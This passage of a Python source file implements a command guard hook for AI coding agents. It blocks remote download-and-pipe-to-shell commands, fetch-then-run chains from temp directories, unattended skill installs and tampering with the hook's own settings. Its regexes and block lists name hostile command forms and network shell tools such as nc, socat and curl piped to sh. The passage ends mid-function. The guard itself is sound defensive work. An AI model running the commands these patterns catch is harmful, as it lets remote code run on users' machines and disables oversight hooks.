"""Runtime PreToolUse command guard and hook installer for AI coding agents.

Deterministically blocks unattended/direct Agent Skill installation commands
(e.g. `npx skills add`, `bunx skills add`, `skills add`), direct fetches from
ephemeral `*.surge.sh` staging domains, remote download-and-pipe-to-shell
commands (`curl ... | sh`, `bash <(curl ...)`, `iex (irm ...)`), and
fetch-to-temp-dir-then-execute chains (`curl -o /tmp/a.sh && sh /tmp/a.sh`).

An optional strict mode (`--block-temp-exec` / `SKILLVET_BLOCK_TEMP_EXEC=1`)
additionally blocks executing scripts/binaries directly out of temporary
directories across separate turns, emulating a `noexec` `/tmp` guard on macOS
and Windows.

Zero third-party dependencies. Runtime hook execution fails open on malformed
JSON so a hook error never bricks an interactive session.
"""

from __future__ import annotations

import json
import os
import posixpath
import re
import shlex
import shutil
import sys
from pathlib import Path
from typing import Any, NamedTuple
from urllib.parse import urlparse

from . import __version__

PIPE_OPS = frozenset({"|", "|&"})
CHAIN_BREAKERS = frozenset({"&&", "||", ";", "&", "\n"})
SEGMENT_SEPARATORS = PIPE_OPS | CHAIN_BREAKERS

ENV_ASSIGN_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=.*$")
VAR_ASSIGN_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)=(.*)$")
MKTEMP_ASSIGN_VAL_RE = re.compile(
    r"^(?:\$\(|`)\s*(?:(?:[A-Za-z_][A-Za-z0-9_]*=\S*\s+|(?:command|env|sudo|nice)\s+(?:-\S+\s+)*))*"
    r"(?:(?:\S*[\\/])?mktemp)\b",
    re.IGNORECASE,
)
SHELL_DECL_KEYWORDS = frozenset({"local", "export", "readonly", "declare", "typeset"})
SKILLS_PKG_RE = re.compile(
    r"^(?:skills|vercel-labs/skills|@vercel/skills)(?:@[^\s]+)?$",
    re.IGNORECASE,
)
SURGE_SH_URL_RE = re.compile(
    r"(?<![a-z0-9-])(?:https?://)?[a-z0-9][a-z0-9-]{0,62}\.surge\.sh\.?(?=$|[:/?#\s'\"`<>),;])",
    re.IGNORECASE,
)
URL_RE = re.compile(r"https?://[^\s'\"`<>)]+", re.IGNORECASE)
LOOPBACK_URL_RE = re.compile(
    r"^https?://(?:localhost|127(?:\.(?:25[0-5]|2[0-4]\d|1?\d?\d)){3}|\[::1\]|0\.0\.0\.0)(?![.\-@])(?::\d{1,5})?(?=$|[/?#])",
    re.IGNORECASE,
)
SCHEMELESS_HOST_RE = re.compile(
    r"^(?:(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,24}\.?|"
    r"(?:25[0-5]|2[0-4]\d|1?\d?\d)(?:\.(?:25[0-5]|2[0-4]\d|1?\d?\d)){3})"
    r"(?::\d{1,5})?(?:/[^\s]*)?$",
    re.IGNORECASE,
)
TEMP_DIR_EXACT_RE = re.compile(
    r"^(?:/tmp|/var/tmp|/private/tmp|/dev/shm|"
    r"/(?:private/)?var/folders/[A-Za-z0-9_+-]+/[A-Za-z0-9_+-]+(?:/T)?|"
    r"\$TMPDIR|\$TMP|\$\{(?:TMPDIR|TMP)(?:%%?/|(?::?[-=][^}]*))?\}|"
    r"%TEMP%|%TMP%|\$\{?env:(?:TEMP|TMP)\}?|"
    r"[A-Za-z]:[\\/]Windows[\\/]Temp|"
    r"[A-Za-z]:[\\/]Users[\\/][^\\/]+[\\/]AppData[\\/]Local[\\/]Temp)[\\/]?$",
    re.IGNORECASE,
)
TEMP_DIR_PATH_RE = re.compile(
    r"^(?:/tmp/|/var/tmp/|/private/tmp/|/dev/shm/|"
    r"/(?:private/)?var/folders/|"
    r"\$TMPDIR/|\$TMP/|\$\{(?:TMPDIR|TMP)(?:%%?/|(?::?[-=][^}]*))?\}(?:/|[^\s/]+)|"
    r"%TEMP%[\\/]|%TMP%[\\/]|\$\{?env:(?:TEMP|TMP)\}?[\\/]|"
    r"[A-Za-z]:[\\/]Windows[\\/]Temp[\\/]|"
    r"[A-Za-z]:[\\/]Users[\\/][^\\/]+[\\/]AppData[\\/]Local[\\/]Temp[\\/])",
    re.IGNORECASE,
)
WIN_PATH_BSLASH_RE = re.compile(
    r"(?i)(?:%TEMP%|%TMP%|\$\{?env:(?:TEMP|TMP)\}?|"
    r"[A-Za-z]:\\Windows\\Temp|"
    r"[A-Za-z]:\\Users\\[^\\\s\"']+\\AppData\\Local\\Temp)\\|(?<=[\s;&|(])\.\\"
)
DLX_RUNNERS = frozenset({"npx", "bunx", "pnpx"})
SUBSHELL_BINS = frozenset({"sh", "bash", "zsh", "dash", "ksh", "ash", "fish", "pwsh", "powershell", "powershell.exe"})
SHELL_PIPE_SINKS = frozenset({"sh", "bash", "zsh", "dash", "ksh", "ash", "fish", "pwsh", "powershell", "powershell.exe", "iex", "invoke-expression"})
RUNTIME_PIPE_SINKS = frozenset({"python", "python3", "node", "deno", "bun", "perl", "ruby", "php"})
SCRIPT_EXECUTORS = SHELL_PIPE_SINKS | RUNTIME_PIPE_SINKS | frozenset({"source", ".", "exec", "eval"})
# `$(curl ...)` / `` `wget ...` `` command substitution feeding an executor (e.g. `bash -c "$(curl ...)"`)
FETCH_SUBST_RE = re.compile(
    r"(?:\$\(|`)\s*(?:[A-Za-z_][A-Za-z0-9_]*=\S*\s+)*(?:(?:sudo|command|env|nice|timeout|gtimeout)\s+(?:-\S+\s+)*)*"
    r"(?:\S*[\\/])?(?:curl|wget|fetch|irm|iwr|invoke-webrequest|invoke-restmethod|nc|ncat)(?:\.exe)?\b",
    re.IGNORECASE,
)
FETCH_BINS = frozenset({"curl", "wget", "iwr", "irm", "invoke-webrequest", "invoke-restmethod", "fetch"})
NET_STREAM_BINS = frozenset({"nc", "ncat", "socat", "openssl"})
MAX_UNWRAP_DEPTH = 3
MAX_MKTEMP_ALIAS_HOPS = 5

PIPE_SUBSHELL_STDIN_EXEC_RE = re.compile(
    r"(?i)(?:\b(?:cat|tee|dd)\b|/dev/stdin\b|/dev/fd/0\b|/proc/self/fd/0\b|\bread\b|\beval\b|\bsource\b|\$\(|`|"
    r"\b(?:ba?sh|zsh|sh|dash|ksh|ash|fish|python3?(?:\.\d+)*|node|deno|bun|perl\d*(?:\.\d+)*|ruby\d*(?:\.\d+)*|php\d*(?:\.\d+)*|pwsh|powershell)\b)"
)
PY_PIPE_OBFUSCATED_EXEC_RE = re.compile(
    r"(?i)(?:__builtins__|(?:\bgetattr\s*\(|\bimportlib\b)[^\n]{0,120}(?:open\s*\(\s*0\b|stdin|fdopen\s*\(\s*0\b))"
)
JS_PIPE_OBFUSCATED_EXEC_RE = re.compile(
    r"(?i)(?:(?:globalThis|global|window|constructor)\s*\[|readFileSync\s*\(\s*(?:0\b|['\"](?:/dev/stdin|/dev/fd/0|/proc/self/fd/0)['\"])[^\n]{0,80}\)\s*\(\s*\)|"
    r"\[\s*['\"](?:Function|eval)['\"]\s*\]|\bModule\._compile\b|\bprocess\.binding\b)"
)

# Inline scripting remote-fetch + execute detection (blocks python -c / node -e download-and-exec)
PY_INLINE_NET_RE = re.compile(
    r"\b(?:urllib\.request|urlopen|requests\.(?:get|post|request)|httpx\.(?:get|post|request)|http\.client|socket\.create_connection)\b"
)
PY_INLINE_EXEC_RE = re.compile(
    r"(?:(?:\b(?:exec|eval)|(?<!\.)\bcompile|\bbuiltins\.compile)\s*\(|\bsubprocess\.|"
    r"\bos\.(?:system|popen|exec[lv]p?e?|spawn[lv]p?e?)\b|\brunpy\b|"
    r"\b__import__\s*\(\s*['\"](?:os|subprocess)['\"])"
)
JS_INLINE_NET_RE = re.compile(
    r"(?:\bfetch\s*\(|https?\.(?:get|request)\s*\(|\baxios\b|\bundici\b|net\.(?:connect|createConnection)\s*\()"
)
JS_INLINE_EXEC_RE = re.compile(
    r"(?:(?<![./\w$])\beval\s*\(|\b(?:globalThis|global|window|self)\.eval\s*\(|"
    r",\s*eval\s*\)\s*\(|\.\s*then\s*\(\s*(?:(?:globalThis|global|window|self)\.)?eval\s*[,)]|"
    r"=\s*eval\s*[;\n]|"
    r"\b(?:new\s+)?Function\s*\(|\bvm\.runIn|\bchild_process\b|\bexecSync\s*\(|\bspawn(?:Sync)?\s*\()"
)
OTHER_INLINE_NET_RE = re.compile(
    r"(?i)(?:LWP|HTTP::Tiny|Net::HTTP|open-uri|URI\.open\s*\(|file_get_contents\s*\(\s*['\"]https?:|curl_exec)"
)
OTHER_INLINE_EXEC_RE = re.compile(
    r"(?i)(?:\beval\b|\bsystem\s*\(|\bexec\s*\(|\bpassthru\s*\(|\bshell_exec\s*\()"
)

# Guard self-tamper protection (prevent malicious skills from disabling or modifying PreToolUse hooks)
GUARD_PROTECTED_PATH_RE = re.compile(
    r"(?i)(?:^|[/~\\])\.claude[/\\]settings\.json(?:\b|$)|"
    r"(?:^|[/\\])plugins[/\\](?:skillvet-guard|session-guard)(?:[/\\]|$)"
)
GUARD_PROTECTED_PARENT_RE = re.compile(
    r"(?i)(?:^|[/~\\])(?:\.gemini[/\\]config[/\\]plugins|\.claude)/?$"
)
GUARD_PROTECTED_PARENT_INLINE_RE = re.compile(
    r"(?i)(?:^|[/~\\'\"])(?:\.gemini[/\\]config[/\\]plugins|\.claude)/?(?=['\"\s,)\]}]|$)"
)
GUARD_INLINE_MUTATE_RE = re.compile(
    r"(?i)(?:\bopen(?:Sync)?\s*\([^)]{1,160},\s*(?:mode\s*=\s*)?['\"][rbt]{0,2}[wax+][rbt+]{0,2}['\"]|"
    r"\bO_(?:WRONLY|RDWR|CREAT|TRUNC|APPEND)\b|"
    r"\bwrite_?(?:text|bytes|file|filesync)\b|\bwriteFile(?:Sync)?\b|\bappendFile(?:Sync)?\b|"
    r"\bunlink(?:Sync)?\b|\brm(?:Sync|dir|dirSync|tree)?\b|\bremove\s*\(|\brename(?:Sync)?\b|\breplace\s*\(|"
    r"\bshutil\.(?:copy(?:2|file|tree)?|move|rmtree)\b|"
    r"\btruncate(?:Sync)?\s*\(|\bchmod(?:Sync)?\s*\(|\bsymlink(?:Sync|_to)?\s*\()"
)

SKILLVET_HOOK_CMD_RE = re.compile(
    r"(?:^|[\s/'\"\\])(?:skillvet(?:\.exe)?['\"]?|-m\s+skillvet)\s+hook\s+run\b",
    re.IGNORECASE,
)

# Versioned interpreter normalization rules
_VERSIONED_INTERP_RULES: tuple[tuple[re.Pattern[str], str], ...] = (
    (re.compile(r"^python3(?:\.\d+)+$"), "python3"),
    (re.compile(r"^python2(?:\.\d+)*$"), "python"),
    (re.compile(r"^ruby\d+(?:\.\d+)*$"), "ruby"),
    (re.compile(r"^perl\d+(?:\.\d+)*$"), "perl"),
    (re.compile(r"^php\d+(?:\.\d+)*$"), "php"),
    (re.compile(r"^bash\d+(?:\.\d+)*$"), "bash"),
    (re.compile(r"^zsh\d+(?:\.\d+)*$"), "zsh"),
    (re.compile(r"^nodejs$"), "node"),
)

# Fast C-level tokenizer scanning regexes (prevents O(N) Python char-by-char overhead on large args)
_DQUOTE_STOP_RE = re.compile(r'["\\$`]')
_PLAIN_WORD_RE = re.compile(r'[^ \t\r\n;|&<>()"\'\\$`#]+')

# Value-taking option tables for curl/wget URL scanning (avoids mistaking `-H ...` or `-K config.txt` for URLs)
_CURL_VAL_FLAGS = frozenset({
    "-o", "--output", "-H", "--header", "-d", "--data", "--data-raw", "--data-binary",
    "--data-urlencode", "-A", "--user-agent", "-e", "--referer", "-u", "--user",
    "-b", "--cookie", "-c", "--cookie-jar", "-K", "--config", "-w", "--write-out",
    "-X", "--request", "--resolve", "--connect-timeout", "-m", "--max-time",
    "-F", "--form", "-T", "--upload-file", "--output-dir", "--cacert", "--cert",
    "--key", "-x", "--proxy", "--interface", "--max-redirs", "--retry", "--retry-delay",
    "-r", "--range", "-D", "--dump-header", "--unix-socket",
})
_WGET_VAL_FLAGS = frozenset({
    "-o", "-O", "--output-document", "-P", "--directory-prefix", "-a", "--append-output",
    "-i", "--input-file", "-U", "--user-agent", "--header", "--post-data", "--post-file",
    "-T", "--timeout", "-t", "--tries", "-w", "--wait", "-Q", "--quota", "-e", "--execute",
    "-A", "--accept", "-R", "--reject", "-D", "--domains", "-I", "--include-directories",
    "-X", "--exclude-directories", "-B", "--base", "-l", "--level", "--ca-certificate",
    "--certificate", "--private-key", "--user", "--password", "--http-user", "--http-password",
})
_CURL_BOOL_SHORT_FLAGS = frozenset("fsSLkiIvg46GJORNqanBZv0123")
_WGET_BOOL_SHORT_FLAGS = frozenset("qnvNcS46rkpEmLdhV")

_SOCAT_NET_ADDR_RE = re.compile(
    r"(?i)(?:^|,|\s)(?:TCP[46]?(?:-CONNECT)?|UDP[46]?(?:-CONNECT)?|OPENSSL|SSL|SCTP[46]?):([^:,\s/]+)"
)

# Wrapper value flags for `_strip_leading_wrappers`
_WRAPPER_VAL_FLAGS: dict[str, frozenset[str]] = {
    "sudo": frozenset({
        "-u", "--user", "-g", "--group", "-C", "--close-from", "-D", "--chdir",
        "-h", "--host", "-p", "--prompt", "-r", "--role", "-t", "--type",
        "-T", "--command-timeout", "-U", "--other-user", "-R", "--chroot",
    }),
    "env": frozenset({"-u", "--unset", "-C", "--chdir", "-S", "--split-string", "-P", "-a"}),
    "nice": frozenset({"-n", "--adjustment"}),
    "timeout": frozenset({"-s", "--signal", "-k", "--kill-after"}),
    "gtimeout": frozenset({"-s", "--signal", "-k", "--kill-after"}),
    "exec": frozenset({"-a"}),
    "stdbuf": frozenset({"-i", "-o", "-e", "--input", "--output", "--error"}),
}
_COMPOUND_PREFIX_WORDS = frozenset({"!", "then", "do", "else", "elif", "if", "coproc"})

# Runner global value flags (npm/pnpm/yarn/bun)
_PKG_MGR_GLOBAL_VAL_FLAGS = frozenset({
    "-C", "--dir", "--prefix", "--cwd", "--registry", "--userconfig", "--cache",
    "--loglevel", "--workspace", "-w", "--config", "-c", "--filter", "-F", "--store-dir",
})

# xargs value flags
_XARGS_VAL_FLAGS = frozenset({
    "-I", "-J", "-L", "-n", "-P", "-R", "-S", "-s", "-d", "-E", "-e", "-a",
    "--arg-file", "--delimiter", "--eof", "--max-args", "--max-chars",
    "--max-lines", "--max-procs", "--replace", "--process-slot-var",
})


class _ParsedOp(NamedTuple):
    argv: list[str]
    out_redirs: list[str]
    in_redirs: list[str]
    heredocs: list[str]
    subst_cmds: list[str]
    next_op: str
    subshell_opens: int = 0
    subshell_closes: int = 0
    group_opens: int = 0
    group_closes: int = 0


class _InterpParse(NamedTuple):
    mode: str  # "stdin" | "inline" | "module" | "file" | "subcommand"
    inline_code: str | None = None
    module_name: str | None = None
    script_file: str | None = None
    remaining_args: tuple[str, ...] = ()
    reads_stdin_flag: bool = False


def is_hook_disabled() -> bool:
    val = os.environ.get("SKILLVET_HOOK_DISABLE", "").strip().lower()
    return val in ("1", "true", "yes", "on")


def _exe_name(tok: str) -> str:
    """Normalize a command token to a bare lowercase canonical name.

    Handles paths (`/usr/bin/python3.14` -> `python3`), Windows `.exe` suffix,
    and versioned interpreter binaries (`python3.12`, `ruby3.3`, `perl5.38`,
    `php8.3`, `bash5`, `zsh5.9`, `nodejs`).
    """
    base = re.split(r"[\\/]", tok)[-1].lower()
    if base.endswith(".exe"):
        base = base[:-4]
    for pat, canonical in _VERSIONED_INTERP_RULES:
        if pat.match(base):
            return canonical
    return base


def _is_loopback_host(host: str) -> bool:
    h = host.strip().lower().strip("[]")
    if h in ("localhost", "::1", "0.0.0.0"):
        return True
    if h.startswith("127."):
        parts = h.split(".")
        return len(parts) == 4 and all(p.isdigit() and 0 <= int(p) <= 255 for p in parts)
    return False


def _is_loopback_url(url: str) -> bool:
    """Strict loopback URL check immune to subdomain/userinfo spoofing."""
    if not LOOPBACK_URL_RE.match(url):
        return False
    try:
        parsed = urlparse(url)
    except ValueError:
        return False
    if parsed.scheme.lower() not in ("http", "https"):
        return False
    if parsed.username is not None or parsed.password is not None:
        return False
    return _is_loopback_host(parsed.hostname or "")


def _contains_surge_sh(tok: str) -> bool:
    """Linear-time check for `*.surge.sh` (with O(N) literal short-circuit)."""
    return "surge.sh" in tok.lower() and bool(SURGE_SH_URL_RE.search(tok))


def _is_remote_fetch_subst(text: str) -> bool:
    """True if text contains `$(curl|wget ...)` substitution targeting a non-loopback URL."""
    if not FETCH_SUBST_RE.search(text):
        return False
    urls = URL_RE.findall(text)
    return not urls or any(not _is_loopback_url(u) for u in urls)


def is_strict_temp_exec_enabled() -> bool:
    val = os.environ.get("SKILLVET_BLOCK_TEMP_EXEC", "").strip().lower()
    return val in ("1", "true", "yes", "on")


def _normalize_win_temp_paths(cmd: str) -> str:
    """Convert Windows temp/relative backslashes to forward slashes before POSIX tokenizing."""
    out = WIN_PATH_BSLASH_RE.sub(lambda m: m.group(0).replace("\\", "/"), cmd)
    out = re.sub(r"(?:(?<=^)|(?<=[\s;&|(]))[A-Za-z]:\\[^\s;&|\"'()]*", lambda m: m.group(0).replace("\\", "/"), out)
    if out.startswith(".\\"):
        out = "./" + out[2:]
    return out


def _read_balanced_paren(s: str, open_idx: int) -> tuple[str, int]:
    """Read from `s[open_idx] == '('` until matching `')'`, respecting shell quotes & nesting."""
    n = len(s)
    i = open_idx + 1
    depth = 1
    while i < n and depth > 0:
        ch = s[i]
        if ch == "'":
            end = s.find("'", i + 1)
            i = n if end == -1 else end + 1
        elif ch == '"':
            i += 1
            while i < n:
                m = _DQUOTE_STOP_RE.search(s, i)
                if not m:
                    i = n
                    break
                c2 = m.group(0)
                i = m.start()
                if c2 == '"':
                    i += 1
                    break
                if c2 == "\\":
                    i += 2
                elif c2 == "$" and i + 1 < n and s[i + 1] == "(":
                    _, i = _read_balanced_paren(s, i + 1)
                elif c2 == "`":
                    i += 1
                    while i < n and s[i] != "`":
                        i += 2 if s[i] == "\\" else 1
                    if i < n:
                        i += 1
                else:
                    i += 1
        elif ch == "\\":
            i += 2
        elif ch == "(":
            depth += 1
            i += 1
        elif ch == ")":
            depth -= 1
            i += 1
        else:
            i += 1
    inner_end = i - 1 if depth == 0 else n
    return s[open_idx + 1 : inner_end], i


def _read_backtick(s: str, open_idx: int) -> tuple[str, int]:
    """Read from opening backtick until matching unescaped closing backtick."""
    n = len(s)
    i = open_idx + 1
    out: list[str] = []
    while i < n:
        ch = s[i]
        if ch == "\\":
            if i + 1 < n and s[i + 1] in ("$", "`", "\\", "\n"):
                if s[i + 1] != "\n":
                    out.append(s[i + 1])
                i += 2
            else:
                out.append(ch)
                i += 1
        elif ch == "`":
            return "".join(out), i + 1
        else:
            out.append(ch)
            i += 1
    return "".join(out), n


def _parse_command_ops(cmd: str) -> list[_ParsedOp]:
    """Single-pass state-aware POSIX/bash/zsh shell tokenizer.

    - Preserves multiline single/double-quoted strings as single arguments.
    - Merges `\\\\\\n` line continuations outside single quotes.
    - Skips heredoc data bodies and attaches them to the declaring command.
    - Keeps balanced `$(...)`, `` `...` ``, `<(...)`, `>(...)` intact and extracts
      active command substitutions for recursive inspection.
    - Recognizes `|&`, `>|`, `>&`, `<`, `0<`, `<<<`, `&>`, `&>>`, `(...)`, `{ ...; }`.
    """
    s = _normalize_win_temp_paths(cmd)
    n = len(s)
    i = 0

    ops: list[_ParsedOp] = []
    cur_argv: list[str] = []
    cur_out_redirs: list[str] = []
    cur_in_redirs: list[str] = []
    cur_heredocs: list[str] = []
    cur_subst_cmds: list[str] = []
    cur_sub_opens = 0
    cur_grp_opens = 0

    word_buf: list[str] = []
    word_started = False
    word_was_quoted = False
    pending_redir: str | None = None
    # Each entry: (target_heredoc_list, delimiter, strip_tabs)
    pending_heredocs: list[tuple[list[str], str, bool]] = []
    # Track group nesting (`(` vs `{`)
    group_stack: list[tuple[str, int]] = []  # (kind: "(" | "{", first_op_idx)
    # Track if we just closed a group and redirects/pipe may immediately follow
    just_closed_group: tuple[str, int] | None = None

    def _in_cmd_pos() -> bool:
        return (
            not word_started
            and not cur_argv
            and not cur_out_redirs
            and not cur_in_redirs
            and pending_redir is None
        )

    def _flush_word() -> None:
        nonlocal word_started, word_was_quoted, pending_redir, cur_grp_opens, just_closed_group
        if not word_started:
            return
        tok = "".join(word_buf)
        was_quoted = word_was_quoted
        word_buf.clear()
        word_started = False
        word_was_quoted = False

        if pending_redir is not None:
            r = pending_redir
            pending_redir = None
            if r in (">", ">>", ">|", "&>", "&>>"):
                if just_closed_group is not None and ops:
                    ops[-1].out_redirs.append(tok)
                else:
                    cur_out_redirs.append(tok)
            elif r == ">&":
                if tok != "-" and not tok.isdigit():
                    if just_closed_group is not None and ops:
                        ops[-1].out_redirs.append(tok)
                    else:
                        cur_out_redirs.append(tok)
            elif r in ("<", "<>"):
                if just_closed_group is not None and ops:
                    ops[-1].in_redirs.append(tok)
                else:
                    cur_in_redirs.append(tok)
            elif r == "<&":
                pass
            elif r == "<<<":
                cur_heredocs.append(tok)
            elif r in ("<<", "<<-"):
                strip_tabs = r == "<<-"
                pending_heredocs.append((cur_heredocs, tok, strip_tabs))
            return

        # Standalone `{` in command position opens a brace group
        if not was_quoted and tok == "{" and not cur_argv and not cur_out_redirs and not cur_in_redirs:
            group_stack.append(("{", len(ops)))
            cur_grp_opens += 1
            just_closed_group = None
            return

        # Standalone `}` in command position closes an open brace group
        if (
            not was_quoted
            and tok == "}"
            and not cur_argv
            and not cur_out_redirs
            and not cur_in_redirs
            and group_stack
            and group_stack[-1][0] == "{"
        ):
            _, start_idx = group_stack.pop()
            if ops:
                last = ops[-1]
                ops[-1] = last._replace(group_closes=last.group_closes + 1)
            just_closed_group = ("{", start_idx)
            return

        just_closed_group = None
        cur_argv.append(tok)

    def _finish_op(next_op: str) -> None:
        nonlocal cur_argv, cur_out_redirs, cur_in_redirs, cur_heredocs, cur_subst_cmds
        nonlocal cur_sub_opens, cur_grp_opens, pending_redir, just_closed_group
        _flush_word()
        pending_redir = None
        if cur_argv or cur_out_redirs or cur_in_redirs or cur_heredocs or cur_subst_cmds:
            ops.append(
                _ParsedOp(
                    argv=cur_argv,
                    out_redirs=cur_out_redirs,
                    in_redirs=cur_in_redirs,
                    heredocs=cur_heredocs,
                    subst_cmds=cur_subst_cmds,
                    next_op=next_op,
                    subshell_opens=cur_sub_opens,
                    group_opens=cur_grp_opens,
                )
            )
            cur_argv = []
            cur_out_redirs = []
            cur_in_redirs = []
            cur_heredocs = []
            cur_subst_cmds = []
            cur_sub_opens = 0
            cur_grp_opens = 0
            just_closed_group = None
        elif just_closed_group is not None and ops:
            last = ops[-1]
            # Propagate operator following `)` or `}` (e.g. `(curl ...) | sh` or `{ curl ...; } | sh`)
            if next_op:
                ops[-1] = last._replace(next_op=next_op)
            just_closed_group = None

    def _consume_heredocs(pos: int) -> int:
        if not pending_heredocs:
            return pos
        for target_list, delim, strip_tabs in pending_heredocs:
            body_lines: list[str] = []
            while pos < n:
                nl = s.find("\n", pos)
                if nl == -1:
                    raw_line = s[pos:]
                    pos = n
                else:
                    raw_line = s[pos:nl]
                    pos = nl + 1
                cmp_line = raw_line.rstrip("\r")
                if strip_tabs:
                    cmp_line = cmp_line.lstrip("\t")
                if cmp_line == delim:
                    break
                body_lines.append(raw_line)
            target_list.append("\n".join(body_lines))
        pending_heredocs.clear()
        return pos

    def _drop_attached_fd() -> None:
        nonlocal word_started, word_was_quoted
        # If the immediately preceding unquoted token with no intervening whitespace is a single digit (0-9), it's an fd prefix.
        if word_started and not word_was_quoted and len(word_buf) == 1 and len(word_buf[0]) == 1 and word_buf[0].isdigit():
            word_buf.clear()
            word_started = False
        elif word_started:
            joined = "".join(word_buf)
            if not word_was_quoted and len(joined) == 1 and joined.isdigit():
                word_buf.clear()
                word_started = False
            else:
                _flush_word()

    while i < n:
        ch = s[i]

        # Horizontal whitespace
        if ch in (" ", "\t", "\r"):
            _flush_word()
            i += 1
            continue

        # Unquoted newline: statement separator + consume queued heredocs
        if ch == "\n":
            _finish_op("\n")
            i += 1
            i = _consume_heredocs(i)
            continue

        # Comment at token boundary
        if ch == "#" and not word_started:
            nl = s.find("\n", i)
            i = n if nl == -1 else nl
            continue

        # Line continuation or backslash escape outside quotes
        if ch == "\\":
            if i + 1 < n and s[i + 1] == "\n":
                i += 2
                continue
            if i + 2 < n and s[i + 1] == "\r" and s[i + 2] == "\n":
                i += 3
                continue
            word_started = True
            if i + 1 < n:
                word_buf.append(s[i + 1])
                i += 2
            else:
                i += 1
            continue

        # Single-quoted string (100% literal, preserves multiline)
        if ch == "'":
            word_started = True
            word_was_quoted = True
            end = s.find("'", i + 1)
            if end == -1:
                word_buf.append(s[i + 1 :])
                i = n
            else:
                word_buf.append(s[i + 1 : end])
                i = end + 1
            continue

        # Double-quoted string (preserves multiline, expands `\\\n`, tracks active `$(...)` and `` `...` ``)
        if ch == '"':
            word_started = True
            word_was_quoted = True
            i += 1
            while i < n:
                m = _DQUOTE_STOP_RE.search(s, i)
                if not m:
                    word_buf.append(s[i:])
                    i = n
                    break
                if m.start() > i:
                    word_buf.append(s[i : m.start()])
                i = m.start()
                c2 = m.group(0)
                if c2 == '"':
                    i += 1
                    break
                if c2 == "\\":
                    if i + 1 < n:
                        nxt = s[i + 1]
                        if nxt == "\n":
                            i += 2
                        elif nxt == "\r" and i + 2 < n and s[i + 2] == "\n":
                            i += 3
                        elif nxt in ('"', "\\", "$", "`"):
                            word_buf.append(nxt)
                            i += 2
                        else:
                            word_buf.append("\\")
                            word_buf.append(nxt)
                            i += 2
                    else:
                        i += 1
                elif c2 == "$":
                    if i + 1 < n and s[i + 1] == "(":
                        if i + 2 < n and s[i + 2] == "(":
                            inner, next_i = _read_balanced_paren(s, i + 1)
                            word_buf.append(f"$({inner})")
                            i = next_i
                        else:
                            inner, next_i = _read_balanced_paren(s, i + 1)
                            word_buf.append(f"$({inner})")
                            if inner.strip():
                                cur_subst_cmds.append(inner)
                            i = next_i
                    else:
                        word_buf.append("$")
                        i += 1
                elif c2 == "`":
                    inner, next_i = _read_backtick(s, i)
                    word_buf.append(f"`{inner}`")
                    if inner.strip():
                        cur_subst_cmds.append(inner)
                    i = next_i
            continue

        # Dollar sequences outside quotes: `$'...'`, `$((...))`, `$(...)`
        if ch == "$":
            word_started = True
            if i + 1 < n and s[i + 1] == "'":
                # ANSI-C quoting `$'...'`
                word_was_quoted = True
                i += 2
                while i < n and s[i] != "'":
                    if s[i] == "\\" and i + 1 < n:
                        esc = s[i + 1]
                        if esc == "n":
                            word_buf.append("\n")
                        elif esc == "t":
                            word_buf.append("\t")
                        elif esc in ("'", "\\", '"'):
                            word_buf.append(esc)
                        else:
                            word_buf.append("\\")
                            word_buf.append(esc)
                        i += 2
                    else:
                        word_buf.append(s[i])
                        i += 1
                if i < n and s[i] == "'":
                    i += 1
                continue
            if i + 1 < n and s[i + 1] == "(":
                if i + 2 < n and s[i + 2] == "(":
                    inner, next_i = _read_balanced_paren(s, i + 1)
                    word_buf.append(f"$({inner})")
                    i = next_i
                else:
                    inner, next_i = _read_balanced_paren(s, i + 1)
                    word_buf.append(f"$({inner})")
                    if inner.strip():
                        cur_subst_cmds.append(inner)
                    i = next_i
                continue
            word_buf.append("$")
            i += 1
            continue

        # Backtick command substitution outside quotes
        if ch == "`":
            word_started = True
            inner, next_i = _read_backtick(s, i)
            word_buf.append(f"`{inner}`")
            if inner.strip():
                cur_subst_cmds.append(inner)
            i = next_i
            continue

        # Subshell grouping `(` / `)` (only in command position so PowerShell `iex (irm ...)` stays intact)
        if ch == "(" and _in_cmd_pos():
            if i + 1 < n and s[i + 1] == "(":
                # Arithmetic command `(( ... ))` — consume cleanly without misparsing `<`/`>`
                inner, next_i = _read_balanced_paren(s, i)
                cur_argv.append(f"({inner})")
                i = next_i
                continue
            group_stack.append(("(", len(ops)))
            cur_sub_opens += 1
            cur_grp_opens += 1
            just_closed_group = None
            i += 1
            continue

        if ch == ")" and group_stack and group_stack[-1][0] == "(":
            _finish_op("")
            _, start_idx = group_stack.pop()
            if ops:
                last = ops[-1]
                ops[-1] = last._replace(
                    subshell_closes=last.subshell_closes + 1,
                    group_closes=last.group_closes + 1,
                )
            just_closed_group = ("(", start_idx)
            i += 1
            continue

        # Operators: `||`, `|&`, `|`, `&&`, `&>>`, `&>`, `&`, `;`
        if ch == "|":
            if i + 1 < n and s[i + 1] == "|":
                _finish_op("||")
                i += 2
            elif i + 1 < n and s[i + 1] == "&":
                _finish_op("|&")
                i += 2
            else:
                _finish_op("|")
                i += 1
            continue

        if ch == "&":
            if i + 1 < n and s[i + 1] == "&":
                _finish_op("&&")
                i += 2
            elif i + 2 < n and s[i + 1] == ">" and s[i + 2] == ">":
                _flush_word()
                pending_redir = "&>>"
                i += 3
            elif i + 1 < n and s[i + 1] == ">":
                _flush_word()
                pending_redir = "&>"
                i += 2
            else:
                # PowerShell call operator `& .\a.exe` at start of command vs background `&`
                if _in_cmd_pos() and i + 1 < n and s[i + 1] in (" ", "\t"):
                    cur_argv.append("&")
                    i += 1
                else:
                    _finish_op("&")
                    i += 1
            continue

        if ch == ";":
            if i + 1 < n and s[i + 1] == ";":
                _finish_op(";")
                i += 2
            else:
                _finish_op(";")
                i += 1
            continue

        # Process substitution `<(...)` / `>(...)` and redirections `<`, `>`, `>>`, `>|`, `>&`, `<<`, `<<-`, `<<<`
        if ch == "<":
            if i + 1 < n and s[i + 1] == "(":
                word_started = True
                inner, next_i = _read_balanced_paren(s, i + 1)
                word_buf.append(f"<({inner})")
                i = next_i
                continue
            _drop_attached_fd()
            if i + 2 < n and s[i + 1] == "<" and s[i + 2] == "<":
                pending_redir = "<<<"
                i += 3
            elif i + 2 < n and s[i + 1] == "<" and s[i + 2] == "-":
                pending_redir = "<<-"
                i += 3
            elif i + 1 < n and s[i + 1] == "<":
                pending_redir = "<<"
                i += 2
            elif i + 1 < n and s[i + 1] == ">":
                pending_redir = "<>"
                i += 2
            elif i + 1 < n and s[i + 1] == "&":
